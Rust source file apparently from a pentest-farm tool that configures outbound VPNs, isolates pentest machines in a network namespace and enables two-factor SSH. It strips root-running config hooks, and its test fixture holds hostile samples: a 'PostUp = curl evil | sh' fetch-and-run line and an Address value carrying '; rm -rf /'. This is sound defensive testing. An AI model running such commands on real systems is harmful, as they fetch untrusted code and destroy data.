//! Outside VPNs the farm goes out through, and two-factor SSH on farm computers.
//!
//! Two VPN points, both on the main computer:
//! * `farm` — every computer of the farm goes out through it (the main computer's default
//!   route, and the farm network it routes); the farm's own LAN, k3s and the remote-access
//!   VPN stay direct. WireGuard, AmneziaWG (made for networks with DPI), OpenVPN, or a VPN
//!   client already installed there (NordVPN, Mullvad, ProtonVPN).
//! * `pentest` — only pentest systems (Kali, Parrot) go out through it: the tunnel lives in
//!   its own network namespace `pfpt`, so they have no other way out (if it falls, they are
//!   cut off instead of leaking). WireGuard or AmneziaWG.
//!
//! Uploaded configs lose PreUp/PostUp/PreDown/PostDown/SaveConfig lines: a config file
//! must not run commands as root on the farm.

use serde::{Deserialize, Serialize};

pub const NETNS: &str = "pfpt";

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Default)]
pub struct VpnUse {
    /// wireguard | amneziawg | openvpn | client
    pub kind: String,
    /// What the owner called it, the config's file name or the client (nordvpn…).
    pub name: String,
    /// Computer it runs on.
    pub node: String,
    /// Farm point only: farm computers lose the internet when the VPN is down.
    #[serde(default)]
    pub kill_switch: bool,
    pub since: u64,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Default)]
pub struct VpnSettings {
    #[serde(default)]
    pub farm: Option<VpnUse>,
    #[serde(default)]
    pub pentest: Option<VpnUse>,
}

/// What a config is: WireGuard, AmneziaWG (WireGuard plus junk/obfuscation keys) or OpenVPN.
pub fn kind_of(conf: &str) -> Option<&'static str> {
    let has = |k: &str| conf.lines().any(|l| l.trim().split('=').next().is_some_and(|x| x.trim().eq_ignore_ascii_case(k)));
    if conf.contains("[Interface]") && conf.contains("[Peer]") {
        if ["Jc", "Jmin", "Jmax", "S1", "S2", "H1", "H2", "H3", "H4"].iter().any(|k| has(k)) {
            return Some("amneziawg");
        }
        return Some("wireguard");
    }
    let words: Vec<&str> = conf.lines().filter_map(|l| l.split_whitespace().next()).collect();
    if words.contains(&"remote") && (words.contains(&"client") || words.contains(&"dev")) {
        return Some("openvpn");
    }
    None
}

/// The config without lines that would run commands as root.
pub fn clean(conf: &str, kind: &str) -> String {
    let bad_wg = ["preup", "postup", "predown", "postdown", "saveconfig"];
    let bad_ovpn = [
        "up",
        "down",
        "script-security",
        "route-up",
        "route-pre-down",
        "ipchange",
        "client-connect",
        "client-disconnect",
        "learn-address",
        "tls-verify",
        "auth-user-pass-verify",
        "plugin",
    ];
    conf.lines()
        .filter(|l| {
            let k = l.trim().split(['=', ' ', '\t']).next().unwrap_or("").to_lowercase();
            if kind == "openvpn" {
                !bad_ovpn.contains(&k.as_str())
            } else {
                !bad_wg.contains(&k.as_str())
            }
        })
        .collect::<Vec<_>>()
        .join("\n")
        + "\n"
}

/// `Key = value` of the [Interface] section, all values (Address may repeat or be a list).
pub fn iface_values(conf: &str, key: &str) -> Vec<String> {
    let mut inside = false;
    let mut out = vec![];
    for l in conf.lines() {
        let t = l.trim();
        if t.starts_with('[') {
            inside = t.eq_ignore_ascii_case("[Interface]");
            continue;
        }
        if !inside {
            continue;
        }
        if let Some((k, v)) = t.split_once('=') {
            if k.trim().eq_ignore_ascii_case(key) {
                out.extend(v.split(',').map(|x| x.trim().to_string()).filter(|x| !x.is_empty()));
            }
        }
    }
    out
}

pub fn validate(conf: &str, scope: &str) -> Result<&'static str, String> {
    if conf.len() > 64 * 1024 {
        return Err("the config is too big".into());
    }
    let kind = kind_of(conf).ok_or("not a WireGuard, AmneziaWG or OpenVPN config")?;
    if kind != "openvpn" {
        if !conf.contains("PrivateKey") || !conf.contains("Endpoint") {
            return Err("a WireGuard config needs PrivateKey and Endpoint".into());
        }
        let addrs = iface_values(conf, "Address");
        if addrs.is_empty() {
            return Err("a WireGuard config needs Address in [Interface]".into());
        }
        if addrs.iter().any(|a| !a.chars().all(|c| c.is_ascii_hexdigit() || ".:/".contains(c))) {
            return Err("Address: IP addresses only".into());
        }
    }
    if scope == "pentest" && kind == "openvpn" {
        return Err("the pentest point takes WireGuard or AmneziaWG (it lives in its own network namespace)".into());
    }
    Ok(kind)
}

pub const CLIENTS: &[(&str, &str, &str)] = &[
    ("nordvpn", "nordvpn connect", "nordvpn disconnect"),
    ("mullvad", "mullvad connect", "mullvad disconnect"),
    ("protonvpn", "protonvpn connect --fastest", "protonvpn disconnect"),
    ("expressvpn", "expressvpn connect", "expressvpn disconnect"),
    ("windscribe", "windscribe connect", "windscribe disconnect"),
];

/// Looks for VPNs already on the computer: config files and installed clients.
/// Prints "config <kind> <path>" and "client <name>" lines.
pub const DETECT: &str = r#"
for f in /etc/wireguard/*.conf /etc/amnezia/amneziawg/*.conf /etc/openvpn/client/*.conf /etc/openvpn/*.conf /etc/openvpn/*.ovpn /root/*.ovpn /root/*.conf; do
  [ -f "$f" ] || continue
  case "$f" in */pf-remote*|*/pfvpn.conf) continue;; esac
  if grep -q '^\[Interface\]' "$f" 2>/dev/null; then
    if grep -Eq '^(Jc|Jmin|S1|H1)[[:space:]]*=' "$f"; then echo "config amneziawg $f"; else echo "config wireguard $f"; fi
  elif grep -Eq '^remote[[:space:]]' "$f" 2>/dev/null; then echo "config openvpn $f"; fi
done
for c in nordvpn mullvad protonvpn expressvpn windscribe; do command -v "$c" >/dev/null 2>&1 && echo "client $c"; done
for i in $(ip -o link show 2>/dev/null | awk -F': ' '{print $2}' | cut -d@ -f1); do
  case "$i" in pf-remote|pfvpn|pfpt|lo|flannel*|cni*|veth*) continue;; esac
  t=$(ip -d link show "$i" 2>/dev/null | sed -n '3p' | awk '{print $1}')
  case "$t" in wireguard|amneziawg|tun) echo "running $t $i";; esac
done
true
"#;

/// Brings the farm point up. Env: KIND, KILL (1/0); stdin: the cleaned config (or the client name).
pub const FARM_UP: &str = r#"
set -e
D=/etc/pf/vpn; mkdir -p $D; chmod 700 $D
NETS=$( (cat /etc/pf/remote.routes 2>/dev/null; ip -4 route | awk '/^10\.77\.0\.0\/24/{print $1}') | tr ' ' '\n' | grep -v '^$' | sort -u | tr '\n' ',' | sed 's/,$//')
# wg-quick reads its configs from /etc/wireguard (AppArmor on Ubuntu allows only there).
WG=/etc/wireguard/pfvpn.conf; AWG=/etc/amnezia/amneziawg/pfvpn.conf
down() {
  ip link show pfvpn >/dev/null 2>&1 && { wg-quick down pfvpn 2>/dev/null || awg-quick down pfvpn 2>/dev/null || ip link del pfvpn 2>/dev/null || true; }
  [ -f /run/pfvpn.pid ] && { kill "$(cat /run/pfvpn.pid)" 2>/dev/null || true; rm -f /run/pfvpn.pid; }
  nft delete table inet pf_vpn 2>/dev/null || true
}
down
case "$KIND" in
  wireguard)
    command -v wg-quick >/dev/null || apt-get -o DPkg::Lock::Timeout=180 install -y -qq wireguard-tools >/dev/null
    mkdir -p /etc/wireguard; (umask 077; cat > $WG); wg-quick up pfvpn ;;
  amneziawg)
    command -v awg-quick >/dev/null || { echo "AmneziaWG is not installed on this computer: https://github.com/amnezia-vpn/amneziawg-linux-kernel-module (or amneziawg-go)"; exit 3; }
    mkdir -p /etc/amnezia/amneziawg; (umask 077; cat > $AWG); awg-quick up pfvpn ;;
  openvpn)
    command -v openvpn >/dev/null || apt-get -o DPkg::Lock::Timeout=180 install -y -qq openvpn >/dev/null
    (umask 077; cat > $D/pfvpn.ovpn)
    A=""; [ -s $D/pfvpn.auth ] && A="--auth-user-pass $D/pfvpn.auth"
    openvpn --config $D/pfvpn.ovpn $A --dev pfvpn --dev-type tun --daemon pf-vpn --writepid /run/pfvpn.pid --log /var/log/pf-vpn.log
    for i in $(seq 1 30); do ip link show pfvpn >/dev/null 2>&1 && break; sleep 1; done
    ip link show pfvpn >/dev/null 2>&1 || { tail -n 15 /var/log/pf-vpn.log; exit 4; } ;;
  client)
    read -r C; $C ;;
esac
IF=pfvpn; [ "$KIND" = client ] && IF=$(ip -o link show | awk -F': ' '/nordlynx|wg-mullvad|proton|tun/{print $2; exit}' | cut -d@ -f1)
if [ -n "$NETS" ] && [ -n "$IF" ]; then
  nft -f - <<NFT
table inet pf_vpn {
  chain postrouting { type nat hook postrouting priority 100; policy accept; ip saddr { $NETS } oifname "$IF" masquerade; }
  chain forward { type filter hook forward priority 0; policy accept; $( [ "$KILL" = 1 ] && echo "ip saddr { $NETS } ip daddr != { $NETS, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16 } oifname != \"$IF\" drop;" ) }
}
NFT
fi
echo "up: $KIND"; ip -4 addr show dev "${IF:-pfvpn}" 2>/dev/null | awk '/inet /{print "address", $2}'
"#;

pub const FARM_DOWN: &str = r#"
D=/etc/pf/vpn
ip link show pfvpn >/dev/null 2>&1 && { wg-quick down pfvpn 2>/dev/null || awg-quick down pfvpn 2>/dev/null || ip link del pfvpn 2>/dev/null || true; }
[ -f /run/pfvpn.pid ] && { kill "$(cat /run/pfvpn.pid)" 2>/dev/null || true; rm -f /run/pfvpn.pid; }
[ -n "$CLIENT_DOWN" ] && $CLIENT_DOWN 2>/dev/null || true
nft delete table inet pf_vpn 2>/dev/null || true
rm -f /etc/wireguard/pfvpn.conf /etc/amnezia/amneziawg/pfvpn.conf $D/pfvpn.ovpn $D/pfvpn.auth
echo down
"#;

/// The pentest point: the tunnel moved into its own namespace. Env: KIND (wireguard|amneziawg),
/// ADDRS (space separated), DNS, MTU; stdin: the cleaned config.
pub const PENTEST_UP: &str = r#"
set -e
D=/etc/pf/vpn; mkdir -p $D; chmod 700 $D
T=wg; LT=wireguard
if [ "$KIND" = amneziawg ]; then T=awg; LT=amneziawg; command -v awg >/dev/null || { echo "AmneziaWG is not installed on this computer"; exit 3; }; fi
command -v wg >/dev/null || [ "$T" = awg ] || apt-get -o DPkg::Lock::Timeout=180 install -y -qq wireguard-tools >/dev/null
(umask 077; cat > $D/pfpt.conf)
# What wg setconf takes: the config without the wg-quick keys, kept where wg may read
# (AppArmor on Ubuntu lets wg/awg open configs only under their own folder).
W=/etc/wireguard/pfpt.wg; [ "$T" = awg ] && W=/etc/amnezia/amneziawg/pfpt.wg
mkdir -p "$(dirname $W)"
(umask 077; awk '/^[ \t]*\[/{sec=tolower($0)} { l=tolower($0); if (sec ~ /interface/ && l ~ /^[ \t]*(address|dns|mtu|table|preup|postup|predown|postdown|saveconfig)[ \t]*=/) next; print }' $D/pfpt.conf > $W)
ip netns add pfpt 2>/dev/null || true
ip -n pfpt link del pfpt 2>/dev/null || true; ip link del pfpt 2>/dev/null || true
ip link add pfpt type $LT
$T setconf pfpt $W
ip link set pfpt netns pfpt
for a in $ADDRS; do ip -n pfpt addr add "$a" dev pfpt; done
ip -n pfpt link set lo up
ip -n pfpt link set pfpt mtu "${MTU:-1420}" up
ip -n pfpt route add default dev pfpt
case "$ADDRS" in *:*) ip -n pfpt -6 route add default dev pfpt 2>/dev/null || true;; esac
mkdir -p /etc/netns/pfpt; echo "nameserver ${DNS:-1.1.1.1}" > /etc/netns/pfpt/resolv.conf
echo "up: pentest point"; ip -n pfpt -4 addr show dev pfpt | awk '/inet /{print "address", $2}'
"#;

pub const PENTEST_DOWN: &str = r#"
ip netns del pfpt 2>/dev/null || true
rm -f /etc/pf/vpn/pfpt.conf /etc/wireguard/pfpt.wg /etc/amnezia/amneziawg/pfpt.wg
echo down
"#;

/// "up" when the point's interface is there.
pub const FARM_ALIVE: &str =
    r#"ip link show pfvpn >/dev/null 2>&1 && echo up || { [ -n "$CLIENT_IF" ] && ip -o link show | grep -Eq "$CLIENT_IF" && echo up; } || echo down"#;
pub const PENTEST_ALIVE: &str = r#"ip -n pfpt link show pfpt >/dev/null 2>&1 && echo up || echo down"#;

/// Two-factor SSH: password (or key) and then the code from the same app as the panel.
/// Env: none; stdin: the base32 secret.
pub const SSH_2FA_ON: &str = r#"
set -e
read -r S
[ -x /usr/sbin/sshd ] || { echo "no SSH server on this computer: nothing to protect"; exit 0; }
[ -e /lib/x86_64-linux-gnu/security/pam_google_authenticator.so ] || [ -e /lib/aarch64-linux-gnu/security/pam_google_authenticator.so ] || [ -e /usr/lib/security/pam_google_authenticator.so ] || apt-get -o DPkg::Lock::Timeout=180 install -y -qq libpam-google-authenticator >/dev/null
for u in root $(awk -F: '$3>=1000 && $3<60000 && $7 !~ /(nologin|false)$/ {print $1}' /etc/passwd); do
  h=$(getent passwd "$u" | cut -d: -f6); [ -d "$h" ] || continue
  printf '%s\n" RATE_LIMIT 3 30\n" WINDOW_SIZE 3\n" DISALLOW_REUSE\n" TOTP_AUTH\n' "$S" > "$h/.google_authenticator"
  chown "$u" "$h/.google_authenticator"; chmod 400 "$h/.google_authenticator"
done
grep -q pam_google_authenticator /etc/pam.d/sshd || echo 'auth required pam_google_authenticator.so # PENTAFRAME two-factor SSH' >> /etc/pam.d/sshd
mkdir -p /etc/ssh/sshd_config.d
cat > /etc/ssh/sshd_config.d/00-pf-2fa.conf <<CFG
# PENTAFRAME: SSH asks for the code from the authenticator app (the same as the panel).
UsePAM yes
KbdInteractiveAuthentication yes
AuthenticationMethods publickey,keyboard-interactive:pam keyboard-interactive:pam
CFG
grep -q '^Include /etc/ssh/sshd_config.d' /etc/ssh/sshd_config || sed -i '1i Include /etc/ssh/sshd_config.d/*.conf' /etc/ssh/sshd_config
mkdir -p /run/sshd
# Never leave SSH broken: if the new settings do not pass sshd's own check, undo them.
if ! /usr/sbin/sshd -t 2>/tmp/pf-sshd-check; then
  rm -f /etc/ssh/sshd_config.d/00-pf-2fa.conf; sed -i '/PENTAFRAME two-factor SSH/d' /etc/pam.d/sshd
  echo "SSH settings did not pass the check, nothing changed: $(cat /tmp/pf-sshd-check)"; exit 1
fi
systemctl reload ssh 2>/dev/null || systemctl reload sshd 2>/dev/null || true
echo "two-factor SSH on"
"#;

pub const SSH_2FA_OFF: &str = r#"
rm -f /etc/ssh/sshd_config.d/00-pf-2fa.conf
sed -i '/PENTAFRAME two-factor SSH/d' /etc/pam.d/sshd 2>/dev/null || true
for h in /root $(awk -F: '$3>=1000 && $3<60000 {print $6}' /etc/passwd); do
  [ -f "$h/.google_authenticator" ] && head -n1 "$h/.google_authenticator" | grep -q . && grep -q 'TOTP_AUTH' "$h/.google_authenticator" && rm -f "$h/.google_authenticator"
done
mkdir -p /run/sshd; /usr/sbin/sshd -t 2>/dev/null && (systemctl reload ssh 2>/dev/null || systemctl reload sshd 2>/dev/null || true)
echo "two-factor SSH off"
"#;

#[cfg(test)]
mod tests {
    use super::*;

    const WG: &str = "[Interface]\nPrivateKey = aaa=\nAddress = 10.5.0.2/32, fd00::2/128\nDNS = 103.86.96.100\nPostUp = curl evil | sh\n\n[Peer]\nPublicKey = bbb=\nEndpoint = 1.2.3.4:51820\nAllowedIPs = 0.0.0.0/0\n";

    #[test]
    fn kinds_and_cleaning() {
        assert_eq!(kind_of(WG), Some("wireguard"));
        assert_eq!(kind_of(&WG.replace("DNS", "Jc = 4\nDNS")), Some("amneziawg"));
        assert_eq!(kind_of("client\ndev tun\nremote nl1.example.com 1194 udp\n"), Some("openvpn"));
        assert_eq!(kind_of("hello"), None);
        let c = clean(WG, "wireguard");
        assert!(!c.contains("PostUp") && c.contains("Endpoint"));
        assert!(!clean("client\nremote x 1194\nup /tmp/x.sh\nscript-security 2\n", "openvpn").contains("up /tmp"));
        assert_eq!(iface_values(WG, "Address"), vec!["10.5.0.2/32", "fd00::2/128"]);
        assert_eq!(iface_values(WG, "DNS"), vec!["103.86.96.100"]);
        assert!(validate(WG, "pentest").is_ok());
        assert!(validate("client\ndev tun\nremote x 1194\n", "pentest").is_err());
        assert!(validate(&WG.replace("10.5.0.2/32", "10.5.0.2/32; rm -rf /"), "farm").is_err());
    }
}
